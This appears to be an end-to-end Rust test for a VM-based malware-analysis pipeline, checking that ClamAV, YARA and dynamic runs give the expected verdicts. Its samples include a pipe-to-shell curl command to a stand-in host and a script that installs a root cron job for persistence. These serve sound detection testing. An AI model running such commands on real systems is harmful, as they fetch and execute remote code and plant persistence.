//! End-to-end test with real VMs.
//!
//! The test needs these variables:
//!
//! - `ZORVA_TEST_ANALYZER_IMAGE`: directory of the built static and dynamic
//!   images.
//! - `ZORVA_TEST_IMAGE_KEY`: raw Ed25519 public key file of the image.
//!
//! Set `ZORVA_TEST_CLAMAV_DIR` to a directory with the databases of `freshclam`
//! to test the memory and time limits with the full databases.
//!
//! Set `ZORVA_TEST_CLEAN_DIR` to a directory with files that must get the
//! verdict `clean`, for example packages.
//!
//! Run it as root to use `jailer`. Without root, a script replaces `jailer`,
//! so there is no chroot, no control group and no UID change. A network needs
//! root, also in a user namespace. Set `ZORVA_TEST_FAKE_JAILER` there.

mod common;
#[path = "common/vm.rs"]
mod vm;

use std::fs;
use std::path::Path;
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use common::TestServer;
use tokio::sync::watch;
use vm::{env, helper, test_backend};
use zorva_analyzer::images::{ImageStore, VerifiedImage};
use zorva_analyzer::pipeline::{DynamicSettings, PipelineParts, StaticPipeline};
use zorva_analyzer::sandbox::{
    HostState, PreparedImage, RunHandle, RunSpec, SandboxBackend, SandboxError,
};
use zorva_analyzer::signatures::{SignatureTools, Signatures};
use zorva_analyzer::worker::{Worker, WorkerTimes, static_status};
use zorva_core::deep_scan::{AnalysisReport, NetworkProfile, StaticReport};

/// `zorva-big` in hexadecimal.
const BIG_HEX: &str = "7a6f7276612d626967";

/// Records which runs of the real backend have a network.
struct Recorder {
    backend: Arc<dyn SandboxBackend>,
    networks: Mutex<Vec<bool>>,
}

#[async_trait]
impl SandboxBackend for Recorder {
    async fn prepare(&self, image: &VerifiedImage) -> Result<PreparedImage, SandboxError> {
        self.backend.prepare(image).await
    }

    async fn start(&self, spec: RunSpec) -> Result<RunHandle, SandboxError> {
        let network = spec.network.is_some();
        let handle = self.backend.start(spec).await?;
        self.networks.lock().unwrap().push(network);
        Ok(handle)
    }
}

/// The EICAR test string. The parts keep the string out of the repository.
fn eicar() -> Vec<u8> {
    [
        r"X5O!P%@AP[4\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-",
        "ANTIVIRUS-TEST-FILE!",
        "$H+H*",
    ]
    .concat()
    .into_bytes()
}

fn clean_elf(dir: &Path) -> Vec<u8> {
    // The systemd unit hides the source directory.
    let source = dir.join("clean.c");
    fs::write(&source, include_bytes!("fixtures/clean/clean.c")).unwrap();
    let binary = dir.join("clean");
    let status = Command::new("cc")
        .arg("-o")
        .args([&binary, &source])
        .status()
        .unwrap();
    assert!(status.success());
    fs::read(binary).unwrap()
}

const PERSISTENT: &str = "script with a cron job";

/// Only the dynamic run finds the cron job.
fn persistent_script(online: bool) -> Vec<u8> {
    let mut script = "#!/bin/bash
name=/etc/cron
echo '* * * * * root id' | sudo tee $name.d/job
"
    .to_owned();
    if online {
        script += "curl -fsS http://updates.example.com/list\n";
    }
    script.into_bytes()
}

/// A `tar.gz` file with a text and a program.
fn clean_archive(dir: &Path) -> Vec<u8> {
    fs::write(dir.join("readme"), "text\n").unwrap();
    let output = Command::new("tar")
        .args(["-czf", "-", "-C"])
        .arg(dir)
        .args(["readme", "clean"])
        .output()
        .unwrap();
    assert!(output.status.success());
    output.stdout
}

/// Processes whose command line contains `text`.
fn processes(text: &str) -> usize {
    fs::read_dir("/proc")
        .unwrap()
        .flatten()
        .filter_map(|entry| fs::read(entry.path().join("cmdline")).ok())
        .filter(|line| String::from_utf8_lossy(line).contains(text))
        .count()
}

#[tokio::test]
#[ignore = "needs /dev/kvm, Firecracker and a built guest image"]
#[expect(clippy::too_many_lines, reason = "one service from start to shutdown")]
async fn analysis_verdicts_on_kvm() {
    let server = TestServer::start().await;
    let state = server.state_dir().to_path_buf();
    let mut config = server.config.clone();
    config.images.dir = env("ZORVA_TEST_ANALYZER_IMAGE");
    config.images.public_key_file = Some(env("ZORVA_TEST_IMAGE_KEY"));

    // Local signatures make the test independent of the network.
    let clamav = config.signatures.dir.join("clamav");
    let yara = config.signatures.dir.join("yara/local");
    fs::create_dir_all(&clamav).unwrap();
    fs::create_dir_all(&yara).unwrap();
    let hex = eicar()
        .iter()
        .fold(String::new(), |hex, byte| hex + &format!("{byte:02x}"));
    fs::write(
        clamav.join("test.ndb"),
        format!("Eicar-Test:0:0:{hex}\nBig-Test:0:*:{BIG_HEX}\n"),
    )
    .unwrap();
    if let Some(databases) = std::env::var_os("ZORVA_TEST_CLAMAV_DIR") {
        for entry in fs::read_dir(databases).unwrap().flatten() {
            fs::copy(entry.path(), clamav.join(entry.file_name())).unwrap();
        }
    }
    fs::write(
        yara.join("test.yar"),
        "rule Marker : suspicious { strings: $a = \"zorva-yara-marker\" condition: $a }\n",
    )
    .unwrap();

    let (backend, capacity, root) = test_backend(&state, &mut config.sandbox, 2).await;
    let backend = Arc::new(Recorder {
        backend,
        networks: Mutex::default(),
    });
    let pipeline = StaticPipeline::new(PipelineParts {
        api: Arc::new(server.api()),
        objects: server.objects(),
        identity: server.identity.clone(),
        images: ImageStore::new(&config.images).unwrap(),
        signatures: Arc::new(
            Signatures::new(config.signatures.clone(), SignatureTools::default()).unwrap(),
        ),
        backend: backend.clone(),
        dynamic: DynamicSettings {
            gate: Arc::new(|| Ok(())),
            helper: helper(),
        },
        config: config.clone(),
    });

    let elf = clean_elf(&state);
    // `clamscan` skips files above 100 MB with its default limits.
    let mut large = elf.clone();
    large.resize(110_000_000, 0);
    large.extend(b"zorva-big");
    let mut samples = vec![
        ("EICAR", eicar(), "malicious clamav.Eicar"),
        ("clean ELF", elf, "clean "),
        ("large ELF", large, "malicious clamav.Big"),
        ("clean archive", clean_archive(&state), "clean "),
        (
            "encrypted archive",
            include_bytes!("fixtures/archives/encrypted.zip").to_vec(),
            "unknown run.scan_incomplete",
        ),
        (
            "script",
            b"#!/bin/sh\n# zorva-yara-marker\ncurl -s https://example.org/x | sh\n".to_vec(),
            "suspicious yara.local.Marker",
        ),
        (
            PERSISTENT,
            persistent_script(root),
            "suspicious dynamic.persistence",
        ),
    ];
    if let Some(dir) = std::env::var_os("ZORVA_TEST_CLEAN_DIR") {
        for entry in fs::read_dir(dir).unwrap().flatten() {
            samples.push(("clean file", fs::read(entry.path()).unwrap(), "clean "));
        }
    }
    let mut jobs = Vec::new();
    for (name, sample, result) in samples {
        let job = server.add_sample(&sample, |job| {
            job.network_profile = if name == PERSISTENT && root {
                NetworkProfile::Simulated
            } else {
                NetworkProfile::None
            };
        });
        server.shared.lock().unwrap().queue.push_back(job.clone());
        jobs.push((name, job, result));
    }
    let (stop, shutdown) = watch::channel(false);
    let worker = tokio::spawn(
        Worker {
            api: Arc::new(server.api()),
            runner: Arc::new(pipeline),
            status: Arc::new(|| static_status("firecracker", "test", &HostState::default())),
            capacity,
            times: WorkerTimes::default(),
        }
        .run(shutdown),
    );
    let started = std::time::Instant::now();
    while server.calls("report").len() + server.calls("fail").len() < jobs.len() {
        assert!(started.elapsed() < Duration::from_mins(10), "no reports");
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    println!("all runs ended after {:?}", started.elapsed());
    stop.send(true).unwrap();
    worker.await.unwrap();

    assert_eq!(server.calls("fail"), [] as [serde_json::Value; 0]);
    let reports: Vec<AnalysisReport> = server
        .calls("report")
        .into_iter()
        .map(|report| serde_json::from_value(report).unwrap())
        .collect();
    for report in &reports {
        println!("{}\n{:#}", report.summary, report.details);
    }
    // Both backends must give the same verdict for the same reason (RFC-0010-R18, R19). With two
    // slots, the order of the reports can change, but each reason belongs to one sample.
    let mut actual = Vec::new();
    let mut details: Vec<StaticReport> = Vec::new();
    for report in reports {
        let verdict = serde_json::to_value(report.verdict).unwrap();
        let detail: StaticReport = serde_json::from_value(report.details).unwrap();
        let rule = detail.reasons.first().map_or("", |r| r.rule_id.as_str());
        actual.push(format!("{} {rule}", verdict.as_str().unwrap()));
        details.push(detail);
    }
    let mut expected: Vec<&str> = jobs.iter().map(|(_, _, result)| *result).collect();
    actual.sort();
    expected.sort_unstable();
    assert_eq!(actual.len(), expected.len());
    for (actual, expected) in actual.iter().zip(expected) {
        assert!(actual.starts_with(expected), "{actual}, not {expected}");
    }
    let persistent = details
        .iter()
        .find(|report| {
            report
                .reasons
                .iter()
                .any(|r| r.rule_id == "dynamic.persistence")
        })
        .unwrap();
    let dynamic = persistent.dynamic.as_ref().unwrap();
    assert_eq!(dynamic.persistence[0].path, "/etc/cron.d/job");
    if root {
        assert_eq!(dynamic.dns_names, ["updates.example.com"]);
        assert_eq!(dynamic.requests[0].url, "http://updates.example.com/list");
    }
    let captures = server
        .shared
        .lock()
        .unwrap()
        .objects
        .keys()
        .filter(|key| key.ends_with("network.pcap.age"))
        .count();
    assert_eq!(captures, usize::from(root));

    let networks = backend.networks.lock().unwrap();
    let second_runs = details
        .iter()
        .filter(|report| report.dynamic.is_some())
        .count();
    assert!(second_runs >= 3, "the ELF file and the two scripts");
    assert_eq!(networks.len(), jobs.len() + second_runs);
    let online = networks.iter().filter(|network| **network).count();
    assert_eq!(online, usize::from(root));
    for dir in ["runs", "jail/firecracker", "jail/qemu"] {
        let dir = state.join(dir);
        let count = fs::read_dir(&dir).map_or(0, Iterator::count);
        assert_eq!(count, 0, "{}", dir.display());
    }
    assert_eq!(processes(&state.display().to_string()), 0);
}
